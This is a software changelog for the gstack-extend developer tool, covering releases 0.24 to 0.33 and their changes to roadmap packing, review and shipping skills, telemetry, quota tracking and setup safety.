- **`/roadmap` records a finished Track on its own instead of waiting for its whole Group.** A Track that shipped with a verified merge, its land-time ID and complete approved scope gets an individual receipt in the shipped history and leaves the plan. Its unfinished siblings repack under the unchanged packing rules, in both `## In Progress` and `## Current Plan`. `## In Progress` now means work you have named (a branch, a session or an open PR), so a shipped sibling alone no longer freezes a Group. The next regeneration is the recorder; shipping may record early only when the complete candidate validates.
- **Track IDs are harder to recycle by accident.** Allocation skips the prefix of every shipped Group and every full historical Track ID. A Group you pin to active work keeps its label whenever the label fits a computed bin, and a tombstone is written only after the pin is released or the work retired. Two pinned Groups that cannot share a bin, or one that must split, stop with the exact IDs and bins and write nothing.
- **Legacy inline `✓ Shipped` and `✓ Complete` markers keep working.** The first regeneration after upgrading previews the conversion count and the receipts it would write, and Hold or a refusal leaves both files byte-identical, unless a complete closure-only candidate that keeps every unfinished bin qualifies. Scheduler and parser runtime and the shared protocol blocks are unchanged.
- **The skill now spells out its write path.** It states the pre-write validation on the complete candidate, the freshness check before Apply, how an interrupted Apply resumes without a duplicate receipt, and when a closure is DONE_WITH_CONCERNS or BLOCKED. The archived v2 state-model spec carries a dated note pointing at it.

### Added

- **Seventeen packing tests lock the receipt contract.** They cover the receipt shape, shipped siblings in both active states, tombstone placement, satisfied blockers, collision warnings and pinned-Group backfill, plus the exact drift and collision messages.

### Fixed

- **Telemetry start and finish rows follow gstack's state-root rule.** With gstack 1.91.11 and later, both rows use the installed logger's state-root helper, so `GSTACK_HOME` and `GSTACK_STATE_ROOT` overrides keep the pair together. The doctor reads the same sink, older loggers retain their legacy sink rule, and real-mode test fixtures include the helper that current gstack scripts require.

## [0.33.4.0] - 2026-10-02

### Added

- **Every stage-run row now says which release wrote it and where its agent, model and effort came from.** New rows in `stage-runs.jsonl` carry `schema_version` (the row format, currently `1`), `producer_version` (the release of the gstack-extend installation that built the row, `null` when its `VERSION` cannot be read) and `agent_source`, `model_source` and `effort_source` (`flag`, `detected` or `unknown`). A value you pass with a flag is labelled `flag` even when it equals what was detected. The first 15 fields keep their order and the five new ones follow. Rows written before this release stay valid and are never rewritten.
- **A published schema for the row.** `docs/stage-runs.schema.json` is one self-contained JSON Schema (draft-07) with a legacy branch for the 13-field and 15-field rows already on disk and a v1 branch for new ones. It replaces the per-field release notes in `docs/telemetry.md`. A new Schema validation section gives a copy-paste Bun command that sorts a ledger into v1, legacy, unsupported-version, other-producer and invalid rows. It reports line, path and keyword for each problem without printing row contents.

### Changed

- **A retried row keeps the metadata it was built with.** A saved row that is appended after an upgrade keeps its exact bytes, including a legacy row without the new fields, and `producer_version` names the release that built it.
- **Telemetry follows the state location the installed gstack selects.** With a newer gstack, the start check, the writer and the doctor all use that gstack's own state-root resolver, and an unavailable resolver gives a reinstall hint instead of a permissions error. Older gstack keeps its existing behavior.
- **Development and tests need Bun 1.2 or newer.** Run `bun install --frozen-lockfile` once per checkout to get the pinned, development-only Ajv 8 that the contract tests use. The runtime install floor stays Bun 1.0, and nothing is added to what users install.

## [0.33.2.0] - 2026-10-01

### Fixed

- **`/full-review` no longer offers to resume a run that already finished.** Every run whose session can be read now ends finished, with a report and a status. That includes runs where every agent found nothing, every finding was dropped, nothing was approved in triage, or you stopped after agent failures. A completed session is archived at the next start without a question. A run that was interrupted mid-way, including one an older version left unfinished, still asks once whether to resume, naming the session's branch, commit and start time.
- **Agent failures get honest options.** Unusable agent output counts as failed. With one failed agent the run proceeds on the others' findings. With two it offers to proceed on partial results, retry (up to three retries per run) or stop; with three it offers a retry or a stop. A stop records a BLOCKED run with a report instead of a half-written session.
- **The start-of-run archive and scoping steps resolve their own paths.** They set up the session directory themselves, refuse to write over an unarchived session, and stop with the error instead of carrying on.
- **Backlog entries can no longer carry a malformed tag.** A file path containing `[`, `]`, `,`, `;`, `|`, a backtick or `$(` (for example `app/[id]/page.tsx`) leaves out the `files=` hint and stays in `Found in`, and several paths join with `|`. A resumed run skips entries whose `Found in` and theme already exist, and a failed commit of those entries finishes as DONE_WITH_CONCERNS with the exact commands to recover. `/pair-review` gets the same tag rule in a follow-up.

### Changed

- **The final handoff and report are complete.** `report.md` is written once, at the end, with the report table first, the branch and commit from the session, and a status that rolls up as NEEDS_CONTEXT, BLOCKED, DONE_WITH_CONCERNS or DONE. A session that is malformed or missing an input stops with NEEDS_CONTEXT before anything is triaged or written.
- **Drift-lock tests cover the run-state rules.** `tests/skill-protocols.test.ts` runs the start-of-run archive block in a sandbox under bash and zsh, including permission failures, and locks the resume rows, the agent-failure prompts, the rollup rows and the commit command. `tests/audit-compliance.test.ts` checks the backlog tag rules against the tag contract.

## [0.33.1.0] - 2026-10-01

### Added

- **Paste a `/review-and-prep` handoff into `/ship-and-land` and keep its completed reviews.** The final prompt now carries a `review-and-prep/v1` marker with the reviewed tree and base. `/ship-and-land` trusts those review outcomes in a new session or on another model after one receipt lookup, then reviews only what changed since. The same marker text in a PR, comment or receipt does nothing.
- **Prose-only PRs get a smaller review.** Docs-only diffs run one read-only fact-check against the repo, ship's documentation audit and the plan and scope checks. Skills, prompts, configuration, tests and active HTML, SVG or MDX content still get the full review. Unknown or mixed scope falls back to full.
- **Docs-only PRs can land on the project's full-suite CI check.** The docs lane runs locally, and an authenticated full-suite check-run on the final head stands in for the full local run. When it is missing or does not run the suite, the required test command runs once locally.

### Changed

- **Reviews run in parallel and stop sooner.** The Red Team runs alongside the first specialist batch, informational suggestions are deferred instead of triggering another pass, and fixes get an independent check of the changed lines instead of a full re-review. The three-cycle cap stays. A malformed or failed optional structured review is recorded as unavailable after one attempt.
- **`/ship-and-land --reviewed` is explicit about what it waives.** It accepts a prior code review and coverage audit only from your own invocation, records them as user-attested, and still runs tests, QA probes, CI, documentation checks, plan completion and manual testing. Merge approval stays yours.
- **Drift-lock tests protect the new rules.** `tests/skill-protocols.test.ts` checks the handoff marker on both the producing and consuming side, the trust boundaries, the docs fallbacks and the docs test policy.

## [0.33.0.1] - 2026-09-30

### Changed

- **The roadmap matches what has shipped.** Eleven merged Tracks move to shipped history as Groups 16, 18 and 21. The Current Plan is Groups 22–26: 14 Tracks built from 25 queued follow-ups, led by stage-runs row versioning. The remaining follow-ups sit in the deferred list with their review context.
- **The README lists the shadow merge gate,** with the command to run it and a link to its usage and verdict contract.
- **Release history and cross-links are complete.** PROGRESS gains its missing 0.29.1.0 row, and design and telemetry doc links now point at the deferred list or the roadmap Track that holds each follow-up.

## [0.33.0.0] - 2026-09-30

### Changed

- **Skill description checks count the complete frontmatter value.** Compliance and setup tests share a reader for plain inline text and literal blocks, enforce the repository's normalized 1024 UTF-16-code-unit cap, and give repair guidance for invalid or oversized descriptions. Boundary, whitespace, and Unicode cases are covered.

## [0.32.5.0] - 2026-09-29

### Added

- **A finish stays with the session that started it.** A start-less finish of a non-resumable skill no longer adopts another session's handoff, or an unknown handoff older than 24 hours. A finish run from a different repository writes nothing unless you pass an explicit session id and start. Resumable skills still pick up their own open start.
- **Telemetry finds gstack on Codex, OpenCode, and Cursor.** The wrapper looks for gstack's logger and config under those hosts, not only on PATH and under Claude. When a helper is missing, the doctor names it and says whether provenance rows still record.

### Changed

- **Provenance follows telemetry's state directory.** Setting `provenance` with a relative state override writes under `~/.gstack-extend`, the same place telemetry reads. Other settings still honor a relative directory.

### Fixed

- **Doctor helper warnings stay consistent while helpers appear or disappear.** The warning text and the resolved paths come from one lookup, and a path that contains a newline stays quoted on one line.
- **Uninstall hints name only links this checkout owns.** Codex, OpenCode, and Cursor uninstall keep the shared commands and tell you how to remove your own. A link that points somewhere else is left in place.

## [0.32.4.0] - 2026-09-29

### Changed

- **`/review-and-prep` asks when a Greptile run cannot finish cleanly.** A failed or cancelled run, a run that never shows up, a run still going after ten minutes, or a reviewed commit that is no longer on the branch now has a recorded choice: change the configuration, waive, keep waiting, or stay in draft. The pull request still gets at most one Greptile review. Staying in draft does not waive that review.

### Fixed

- **A legacy `triggerOnUpdates: true` setting no longer looks like review-on-ready only.** It counts as automatic review on open, push, and rebase, so waiving Greptile cannot leave a later push to start a second review that nobody triages.

## [0.32.3.0] - 2026-09-29

### Changed

- **`/full-review` uses the current severity names and one closing question.** Triage order is critical, then necessary, then nice-to-have. When every agent finds nothing, the run goes to the final question instead of asking twice. Stale plan-section cites are gone. Each agent prompt still states what the severities mean.

## [0.32.2.0] - 2026-09-29

### Added

- **Layout Scaffolding stops before it writes outside the project.** Before any `mkdir` or move, `/roadmap` resolves each docs directory and move destination against the audited project root. A path that lands outside that root is refused unless you authorize that exact resolved target for this one apply. A tracked move through a linked directory or a submodule stops the whole batch with nothing written. Ordinary Apply does not grant an external write.

## [0.32.1.1] - 2026-09-29

### Changed

- **`/pair-review` says the same rules in fewer words.** Four repeated sentences are gone: the add-item reject-and-re-present rule, parked-bug triage on early done, the archive option for a new session, and "when ambiguous, ask." Protected blocks, prompts, and option text are unchanged. The file is 1 line and 82 bytes shorter. No runtime or accuracy change.

## [0.32.1.0] - 2026-09-28

### Added

- **Join local telemetry rows with a written contract.** Pair gstack-extend's own stage-runs with skill-usage on `(skill, session_id)`. The contract says when that match is structural correspondence rather than proof the outcome belongs to that start, including same-root collisions and an explicit retry. Tests lock the field table, allowed values, worked example, and those cases against rows the tools emit.

### Changed

- **Stage-runs version notes name fields v0.29.0.0 did not announce.** `route` and `entrypoint_raw` are present from v0.29.0.0, and `agent` accepts `cursor` from that version. Earlier rows omit those keys. Treat an absent key as unknown.

### Fixed

- **A null Cursor model no longer reads as "the run named no model."** The Cursor section states that the current reader cannot parse the Conductor store's numeric timestamps and list-valued model parameters, so model and effort stay null even when the store names a model.

## [0.32.0.0] - 2026-09-26

### Changed

- **Find each skill at a glance.** The README now gives one short summary per skill and links to its full instructions. Installation details have their own guide, and quota tools appear before acknowledgments.
- **`/implement` and `/review-and-prep` are established workflows.** Both are now marked Stable. Credits recognize Claude Code, Codex, and Grok (via Cursor).

### Removed

- **`/review-apparatus` and `/test-plan` are retired.** Their instructions and dedicated tooling are removed. Setup cleans up copies and links owned by this checkout while preserving personal files and foreign installs. In projects initialized with older templates, delete the two retired commands' routing rules from `CLAUDE.md` or `AGENTS.md`; upgrades leave those project files untouched.

## [0.31.0.0] - 2026-09-26

### Added

- **Finish a prepared pull request with `/ship-and-land`.** It reuses a verified review-and-prep receipt, runs the checks that are missing or stale, then ships and lands on GitHub. Greptile still runs at most once per PR. Merging still needs your approval in that session.

### Changed

- **`/review-and-prep` now hands the next session to `/ship-and-land`.** `/implement` points at the same handoff. Setup installs the skill with the others.

### Fixed

- **A check that never ran cannot count as a passing test, and auto-merge is read again while CI waits.** Skipped, neutral, and `pull_request_target` results do not satisfy the test gate. If auto-merge or the merge queue turns on before you approve that exact head, the run stops.

## [0.30.0.0] - 2026-09-26

### Added

- **Ask whether a change would merge, without merging it.** `bin/merge-gate check` scores a git range or a pull request against a complexity budget: net lines, new files, new dependencies, new public API, and churn. Pull-request mode also reads draft, review, and check status. A "no" still exits 0. The command records the evidence it used, and `replay` rescores that evidence under another budget. It cannot push, merge, or update refs.

### Fixed

- **A checkout cannot aim the gate at a different forge.** A nameless SSH alias only matches github.com, and that check happens before `gh` runs. Remote URLs come from stored config, so a local `insteadOf` rewrite cannot retarget them. The saved decision is keyed by forge plus repository, and dependency URLs do not keep query-string secrets.

## [0.29.4.0] - 2026-09-26

### Added

- **Install skills for Cursor.** `setup --host cursor`, and `setup --host auto` when the `cursor` command or `~/.cursor` is present, writes native skill copies under `~/.cursor/skills`. Auto mode still leaves `~/.cursor` absent when Cursor is not detected. A skill you already edited is left alone, and uninstall removes only copies from this checkout. If `~/.cursor/skills` is another host's skills directory, setup skips Cursor instead of replacing that host's files.

### Changed

- **Upgrade and init preambles run code only from a verified gstack-extend checkout.** A project-local `.claude/skills/<skill>/` install no longer resolves an extend root: its update check is skipped, and `/gstack-extend-init` stops until you run `./setup --host auto` from the gstack-extend checkout. A verified root prints `EXTEND_ROOT:` and a paste-safe `_EXTEND_ROOT=` line. Later commands that need the root start with that line. A home install that does not verify prints `EXTEND_ROOT_UNVERIFIED:` with the cause and the fix. Session-state steps refuse to source a helper until that root is verified.

### Fixed

- **Setup leaves skill symlinks alone unless they point at a gstack-extend checkout.** A relative link into this checkout, or into a deleted checkout that setup's own pointer still names, is still refreshed or removed. Any other link is left in place.

## [0.29.3.0] - 2026-09-25

### Added

- **Check what evidence makes a review independent of its authors and primary reviewer.** The design guide defines the policy, maps current host routing, and includes runnable reference calculations and exact replay examples. Static results, synthetic examples and reconstructed metadata are clearly separated from measured review evidence; the original empirical study remains unfinished.

## [0.29.2.0] - 2026-09-25

### Fixed

- **Init reports failures without losing recoverable state.** Missing jq and invalid registries stop before project writes. Directory and template-write failures stop initialization with the failed path. Failed audits retain files and registration, show both diagnostic streams, and print a Bash-safe retry that preserves the project name and handles shell-special paths.
- **Fresh init keeps actionable audit output visible.** Only sections with a single exact passing status are hidden; warnings, unknown or conflicting statuses, diagnostics, and migration output remain. Large audit sections no longer slow down filtering. Embedded filename line breaks cannot forge sections, and multiline move suggestions require manual review instead of naming the wrong file.
- **Setup registers the tool in HOME’s registry.** An inherited direct-init state override no longer redirects self-registration or its printed retry. Failures show the full diagnostic output while installation remains usable.

### Changed

- **Template selection follows the canonical project layout.** Init uses one file list to select and order templates, preserving existing files and roadmap content during migration.

## [0.29.1.0] - 2026-09-25

### Fixed

- **`roadmap-audit` no longer treats a root `CLAUDE.md` as proof the repo uses gstack-extend.** The missing-`docs/` warning now fires only when the audited repo has a real file at `bin/roadmap-audit`, has no `docs/` directory, and has no `TODOS.md`, `ROADMAP.md`, or `PROGRESS.md` at the root. A bare repo, a `CLAUDE.md`-only repo, a global install of the audit tool, and registry membership alone stay quiet. A root project doc still gets placement guidance and suppresses the missing-directory warning.
- **A v1 roadmap's migration hint names the archived spec.** `MIGRATION_NEEDED` points at `docs/archive/roadmap-v2-state-model.md` in the gstack-extend source checkout.

## [0.29.0.1] - 2026-09-24

### Changed

- **The roadmap now starts at Groups 16–19, with Group 15 in shipped history.** Inbox items are placed or deferred, and the README matches v0.29.0.0, including the quota ledger section above the license.
- **Older release notes name external tools generically.** The history of what shipped is unchanged.

## [0.29.0.0] - 2026-09-24

### Added

- **Ask the local quota ledger how much capacity and consumption a run used.** `gstack-extend quota status`, `runs`, `summary`, `sample`, `intervals`, `settle`, and `probe` read Claude, Codex, and Cursor only when you run them. Telemetry start and finish never start a vendor read. Results stay on this machine, account ids are hashed, and `gstack-extend doctor quota` reports whether the store and the adapters are usable. Adapters stay experimental until a full day of live reads exists.

### Changed

- **`/implement` looks for its handoff in the gstack project directory, then `.context`, then `~/scratch`.** The first location that exists is the one the skill writes.

### Fixed

- **Quota errors now include `retry_at` when a vendor or exchange backoff is active.** `doctor` still exits 0 when the store cannot be read, and exits with the real usage code when the arguments are invalid.
- **A run keeps the auth, pool, and Cursor charges that belong to it.** API usage stays off subscription intervals, another account's Codex rollout is ignored, and a Cursor row with no events expires instead of looking final.

## [0.28.0.0] - 2026-09-21

### Added

- **Skill-finish telemetry now records the execution provenance behind each local run.** When enabled, `gstack-extend-telemetry finish` writes the harness, model, and effort to a separate local ledger at `~/.gstack-extend/analytics/stage-runs.jsonl`, so you can distinguish how a skill actually ran without sending that data through gstack telemetry.

### Fixed

- **Provenance recording refuses unsafe local paths.** FIFOs, symlinks, and extra hard links at its configuration, handoff, skill-usage, or ledger paths are skipped instead of being read or written, so a telemetry attempt cannot block a skill or write into an aliased file.
- **Skill-usage retries survive a broken provenance configuration or handoff directory.** A best-effort provenance failure no longer prevents the existing skill-usage telemetry path from retrying.

## [0.27.2.0] - 2026-09-21

### Added

- **All nine skills now record local start and finish telemetry.** `/implement`, `/review-and-prep`, `/gstack-extend-init`, and `/gstack-extend-upgrade` join the five that already did. Each run appends a start row and a finish row that share a session ID to `~/.gstack/analytics/skill-usage.jsonl`, with the session's wall-clock duration and reported outcome. Nothing is recorded when telemetry is off, and a missing gstack or Python 3.9+ skips telemetry without failing the skill. `GSTACK_EXTEND_TELEMETRY_DEBUG=1` explains any skip.
- **`gstack-extend doctor telemetry [--days N] [--json]` shows whether it is working.** Per-skill starts, finishes, pairing percentage, and a decision message when a skill drops under 95% with real usage behind it. `/pair-review`, `/review-and-prep`, and `/test-plan` are resumable, so their open starts are reported separately instead of counting against the ratio. It also warns about a stale wrapper, an old gstack logger, or a wrapper copied without its library, and always exits 0. `docs/telemetry.md` covers setup, the sink, and why these rows are separate from a multi-machine retro tool's transcript-derived counts.

### Changed

- **The telemetry blocks in each skill are two short calls with nothing to copy.** Start and finish call `gstack-extend-telemetry start|finish`; finish recovers the session and start time from a per-repository, per-skill handoff, so skills no longer paste `session=`/`start=` values between blocks or do their own arithmetic. Finish records outcome `unknown` until the skill sets the real result.
- **The wrapper is found safely.** The lookup walks PATH, the canonical install, then `.extend-root` pointers, and accepts only an absolute file that speaks the current protocol. A relative PATH entry such as `node_modules/.bin` can no longer run a helper planted in a repository, an older wrapper another checkout linked onto PATH is skipped, and the blocks work when zsh is the agent's shell. `setup` now writes the `.extend-root` pointer for Claude installs too, while a customized regular-file `SKILL.md` stays protected on install and uninstall.
- `gstack-extend doctor` with no subcommand prints the telemetry usage line instead of "coming in a future Group".

### Fixed

- **Finishing an extend skill no longer disturbs other running gstack sessions.** The old wrapper let gstack's cleanup sweep other sessions' in-flight markers and log them as crashed runs. Completions now pass `--no-sweep` (gstack 1.80.0.0 or newer); an older logger is skipped with an explanation instead.
- A failed run whose message starts with `--` (for example `--error-message "--dry-run rejected"`) is recorded instead of dropped, and an explicit session ID no longer borrows another session's start time.
- The wrapper follows chains of symlinks, distinguishes repositories whose paths differ only by a carriage return, and the doctor no longer hangs on or loses its report to a FIFO, an absurdly nested JSON line, or an unrunnable config helper.
- Drift-lock tests pin the nine blocks and their documented copy, and the telemetry suites now remove their temporary directories.

## [0.27.1.0] - 2026-09-14

### Changed

- **`/review-and-prep` hands off to `/ship` and `/land-and-deploy` with a short prompt again.** The copyable prompt now names the PR, the prepared HEAD, the plan, the receipt comment, and Greptile's status, then lets `/ship` and `/land-and-deploy` run their own procedures. The old prompt restated both skills' steps, overrode `/ship`'s re-run rules, and inlined the whole review record, roughly 100 lines that fought the skills it handed off to.
- The prompt points at the receipt comment by URL, author, and marker, and tells the next session to trust it only when the author and SHA match live state. It also says to update this PR rather than open another, lists any unrelated local changes to leave uncommitted, and marks Greptile findings as already triaged so only newer feedback gets handled.

### Removed

- The receipt no longer records deployment context or "remaining /ship work", since nothing read either. The README example receipt shows a "Not run" row instead, and drift-lock tests pin the new prompt's fields and keep `/ship` procedure out of it.

## [0.27.0.0] - 2026-09-09

### Added

- **New `/implement` skill fills the gap between planning and shipping.** Executes an approved plan, runs a light 1:1 completeness check against it (not a full review matrix), and hands off a copyable `/review-and-prep` prompt for a fresh session in the same workspace and branch. It never commits, pushes, creates PRs, or does release work — the workflow is now `/autoplan → /implement → /review-and-prep → /ship → /land-and-deploy`.
- Equivalent implementations require rationale and evidence; dropping or deferring in-scope work requires an explicit user decision; unfinished implementation blocks a successful handoff.
- `setup`, `CLAUDE.md`, README, and the init `CLAUDE.md.tmpl` all route to the new skill. Installer and protocol tests confirm `/implement` is registered on upgrade and pin its load-bearing behavior.

## [0.26.2.0] - 2026-09-06

### Fixed

- **`/review-and-prep` runs Greptile at most once per PR.** The allowance spans commits, sessions, hosts, nested reviews, and the `/ship` handoff. Existing automatic or manual runs count, and later fixes or base merges are reviewed and tested locally instead of requesting another run. The per-SHA retry and three-round loops are gone.
- **The latest base is merged before review.** When the fetched target base is not already an ancestor of HEAD, the workflow merges it into the feature branch before local review, tests, and the first Greptile trigger, so the bot reviews the integrated result.
- **A silent Greptile no longer stalls preparation.** Around 10 minutes the agent checks MCP status directly and, without MCP, verifies the trigger comment was actually posted; a missing trigger gets the first request. After 10 minutes with a correctly posted comment and still no verifiable status or result, preparation continues on local review and records Greptile as unverified. Queued or running reviews keep waiting; explicit failures still block.

### Added

- **Manual testing pauses preparation at the right point.** When required user testing remains, the workflow finishes `/review` and local checks, commits and pushes the draft PR, saves a `PAUSED — manual testing required` receipt, and hands off to `/pair-review` with Greptile postponed and the PR still draft. `/review-and-prep resume` picks up the same draft, maps PASSED and PASSED_BY_COVERAGE results back to the completion matrix, and refreshes only invalidated checks.
- Drift-locks pin the Greptile-once rule, the base-merge step, the no-response fallback, and the pause/resume checkpoint, and assert the removed retry wording stays gone.

### Changed

- README describes the once-per-PR rule, the base merge, the 10-minute fallback, and the pause/resume flow, including the receipt rows they add.

## [0.26.1.0] - 2026-09-06

### Fixed

- **`/review-and-prep` recognizes all three root Greptile markers.** `greptile.json`, `.greptile.json`, and a nonempty `.greptile/` count at the base tip or intended head. The dotted file signals local intent, without assuming the bot reads it. Marker changes require an explicit policy decision before readiness, and a user-approved skip reaches nested reviews. Unknown effective settings still require a completed review of the pushed commit.
- **Rejected pushes have a defined recovery boundary.** Rebased or amended published history stops for user or Conductor reconciliation; the workflow never merges old commits back in or force-pushes. Transient failures may retry only after verifying the destination, while other rejections leave durable blocker evidence.

### Changed

- Greptile applicability lives in Step 1 and draft-once behavior in one bold rule. Steps 4 and 5 retain their exact pinned gate sentence. Receipt and request examples now explain author checks, evidence corroboration, and explicit deferrals.
- The three installer-related test suites share one independently hardcoded expected-skill list. The exact comparison against `setup` remains, and the selector follows the helper imports without manual touchfile entries.

### Added

- Four installer regressions cover valid personal skill symlinks across Claude, Codex, OpenCode, and auto-detected hosts. The existing hard stop preserves the personal link and prevents installation on every selected host; README explains resolving the collision.
- A first-run `/review-and-prep` walkthrough and examples of the review receipt and both HTML markers.

## [0.26.0.0] - 2026-09-06

### Added

- **`/review-and-prep` bridges implementation review and `/ship`.** It runs the full installed `/review` (core checklist plus the specialist and adversarial sections resolved from the source installation), runs local tests, commits and pushes an unversioned draft PR, and marks the PR ready exactly once. It never toggles a ready PR back to draft and never assigns a version; `/ship` keeps that.
- **Greptile runs only when it applies.** The gate is a root `.greptile.json` (checked at the base tip and the PR head) plus a PR that is not docs-only. When it applies, the skill triggers through MCP or an `@greptileai` comment, waits for a completed review of the final pushed SHA against the same base, fixes sensible findings, and re-reviews. Otherwise every Greptile component is skipped, including inside nested `/review` calls.
- **Every in-scope requirement is verified before readiness.** The skill builds a completion matrix from the approved plan, or from the agreed task when no plan exists, with no 50-item cap. Items must be VERIFIED or explicitly DEFERRED BY USER; partial, missing, or unverifiable items block readiness.
- **A portable receipt and a copyable handoff prompt.** The PR body (and a marked PR comment that survives `/ship`'s body regeneration) carries per-stage review evidence, test evidence, settled decisions, and the scope fingerprint. The final output is a `/ship` then `/land-and-deploy` prompt that tells the next session to reuse current review conclusions and rerun only missing or stale checks; test lanes need a same-machine ledger match or a rerun.
- **Safety rails baked in.** The skill refuses to run on the base branch, treats PR comments, bot output, and its own receipt as untrusted until corroborated against live state, scans every PR body write for credentials, honors Greptile request markers only from the running account, reads Greptile's label and ignore rules before triggering, and reads back head and base after marking ready.
- `/review-and-prep` is registered in `setup` for every supported host, routed from `CLAUDE.md` and the init template, and documented in the README.

### Changed

- **`setup` derives its Codex/OpenCode path-rewrite list from the `SKILLS` array** instead of a second hand-maintained copy, so registering a skill is a one-line change.
- Installer tests now cover uninstall for every registered skill and the upgrade path that adds a newly registered skill to an existing install. Drift-locks pin `/review-and-prep`'s load-bearing prose and forbid destructive git/GitHub commands in it.

## [0.25.0.0] - 2026-08-17

### Added

- **`/roadmap` now splits Future and Shipped by default.** Deferred items live in `docs/roadmap-future.md` and keep the review context that used to get crushed to one line. Shipped history lives in `docs/roadmap-shipped.md`. ROADMAP always carries both pointers, even when Future is empty.
- **`roadmap-audit --future-index`.** Gather loads title, source tag, and first sentence instead of reading the whole Future file. New projects get both satellite files from `gstack-extend init`.

### Changed

- **Future apply is surgical.** Items that stay deferred keep their existing text. Apply deletes killed, discharged, or promoted titles and appends new ones — it does not rewrite the Future file from scratch.

### Fixed

- **An empty Future satellite no longer eats leftover inline bullets.** Init `--migrate` will not plant a header-only stub next to an existing ROADMAP. Audit tells you to copy the live bullets, not delete them. A `History:` pointer with no shipped file now fails instead of silently dropping frozen IDs.

## [0.24.6.0] - 2026-08-15

### Fixed

- **A failed setup no longer loses the upgrade window.** `bin/update-run` writes the pre-pull version to `$STATE_DIR/migrations-hop-from`. If setup dies after the pull, the next `update-run` still sees the old version and runs the in-window scripts. The helper clears hop-from only after a completed scan.
- **A failed migration retry no longer crashes when VERSION is unreadable.** The failed-ledger path skips `semver_lte` unless NEW is semver, then retries every failed name instead of aborting under `set -u`.

## [0.24.5.1] - 2026-08-15

### Changed

- **Two 15B holes are now on the upgrade backlog, before any real `v*.sh`.** A failed-ledger retry must not crash when VERSION is `unknown`. A setup failure after pull must not drop in-window scripts. Helper-path tests ship with those fixes.

## [0.24.5.0] - 2026-08-15

### Added

- **Upgrade-path migrations hook.** After `./setup` and before checkout-restore, `bin/update-run` runs the pulled `bin/lib/run-migrations.sh`. A version window selects candidates; `$STATE_DIR/migrations-applied` and `migrations-failed` are the applied-set. Failed scripts print `MIGRATION_WARN <name> exit=<n>` and retry on the next `update-run` even when OLD==NEW. A script that reads stdin cannot swallow later migrations. No production `migrations/v*.sh` yet — only `migrations/.gitkeep`.
- **`/gstack-extend-upgrade` names a failed migration.** On `UPGRADE_OK` plus `MIGRATION_WARN`, the skill names the script and tells you to retry with `bin/update-run` (re-running the skill after a successful git pull sees `JUST_UPGRADED` and will not invoke the runner). The shared upgrade-flow block is unchanged.

## [0.24.4.0] - 2026-08-15

### Changed

- **/roadmap drain can discharge already-done work.** Inbox items that already landed get `discharged@<sha>` plus one line of evidence, distinct from kill (judgment). Each regen reports both counts so the authored-false rate is visible. Leftover Current Plan / Future bullets are re-checked against HEAD, not copied forward.
- **Packer adjacency is the only derived edge list.** Do not add a second hand-written critical path next to the generated Execution Map.
- **Literal claims are a distinct class.** Tree-facts (caller counts, "exactly N") split premise from task, keep the source cite, and re-grep this turn. Work-order cards stay unstamped.
- **Standing constraints can refuse a Track**, not just shape how it is written.

## [0.24.3.0] - 2026-08-15

### Added

- **Track 15A locks the remaining shared fragments.** The Conductor visibility head is a `SHARED:conductor-visibility-head` block in pair-review, full-review, review-apparatus, and test-plan. Tests extract it from full-review and fail if any of the four files drift. Roadmap's fail/advisory section lists are pinned to exact sets. `SIZE_LABEL_MISMATCH` stays a known fossil (a SIZE body label, not a section). `setup`'s `SKILLS=(` list parses through a shared helper, with explicit SETUP / PROTOCOL / PREAMBLE / CONDUCTOR cohorts so `gstack-extend-init` stays install-only.

### Changed

- **The 15A ROADMAP card matches the lock.** `_touches:`, `_produces:`, and the three task bullets describe the Conductor wrap, exact-set drift test, and explicit cohorts — not the rejected `REQUIRED_VERBATIM_BLOCKS` / `setup − upgrade` design.

## [0.24.2.0] - 2026-08-15

### Fixed

- **Packing is invariant under ID rename and regroup.** FFD, bin membership, and same-layer order tie-break by packIdent (scheduling touches + title with IDs stripped), never by ID or live document order. Write-then-renumber is a fixpoint. Identical packIdent pairs warn in STYLE_LINT. STYLE_LINT closes the bin DAG at the same fillCap as PACKING.
- **`roadmap-renumber` only rewrites real IDs.** Group numbers need a `Group ` / `group=` left context (a bare `6` is a count). Track IDs skip filenames, `item=`, and version tails. Maps reject kind flips and duplicate destinations. STRUCTURE fails an unshipped Track whose letter is not its Group.
- **STYLE_LINT unordered-collision uses the closed DAG.** Warn only when a colliding pair has no path in `_blocked-by`, the packer bin DAG, or written Group `_Depends on:`. Packer-serialized same-file pairs and wave-1-vs-wave-9 pairs stop flooding the lint. Bolt @ 3db617c7: 253 warns → 8 (the remaining 8 are parallel branches with no path).

### Added

- **`bin/roadmap-renumber --map old=new,…`.** One atomic pass across ROADMAP/TODOS/PROGRESS/designs/archive. Digit/letter lookarounds so `Group 147_` italics match. Dated-historical mentions (`split from the 2026-08-14 103A`, `the retired 104C`) stay put. `--dry-run` and `--map-file` supported.

### Changed

- **Current Plan numbers recycle.** Only SHIPPED IDs are frozen. Regen starts at the first free number after shipped history. `_tombstone: N, M` is data the audit reads — unshipped Groups may not reuse those numbers. Track letters match their Group. Splits get the next letter; the renames table carries lineage. Dotted split IDs are legacy. Current-plan origin tags resolve by title at inbox drain, not by number.

## [0.24.1.0] - 2026-08-15

### Fixed

- **Packer fill width is one number.** FFD and tail-absorb both use `min(parallelism_cap, 8)`. A leftover over the cap stays a ready sibling. PACKING can pass at a configured width other than 8.
- **Collision spill re-layers dependents.** A track pushed to a later bin no longer prints at a higher layer than something that `_blocked-by` it. Launch-by-DAG was already correct; the printed layers now match.
- **Bins print in topological order.** `DEPENDS` `Group <bin N>` is paste-ready — assign Group numbers in print order, no hand sort.
- **One width knob.** Group size is `fillCap(parallelism_cap)`, not a separate `max_tracks_per_group`. COLLISIONS and PARALLELISM_BUDGET use that number. Ready-sibling overflow no longer fails the budget — only a single Group wider than the cap does.

## [0.24.0.0] - 2026-08-15

### Changed

- **The packer is the scheduler.** `bin/roadmap-pack` fills bins up to `parallelism_cap` from track `_blocked-by:` and `_touches:` only. Group `_Depends on:` is output you paste after naming the bins — writing it does not change the schedule. Output includes `CRITICAL_PATH` and ready-to-paste `DEPENDS` lines.
- **Pack a draft, not the live file.** `/roadmap` Step 2 runs `bin/roadmap-pack --from /tmp/draft-tracks.md` (or `--stdin`) so first-run empty is not a mystery. `BINS: EMPTY` means no unshipped Tracks (the hint says why). `BINS: CYCLE` means a `_blocked-by` loop — no fake schedule.
- **SIZE is 5-warn / 6-fail.** Weight 5 prints `WEIGHT_WARN` (raise `roadmap_max_session_weight` if this repo ships that as one PR). Weight ≥6 still fails. XL is 5, not an automatic split.
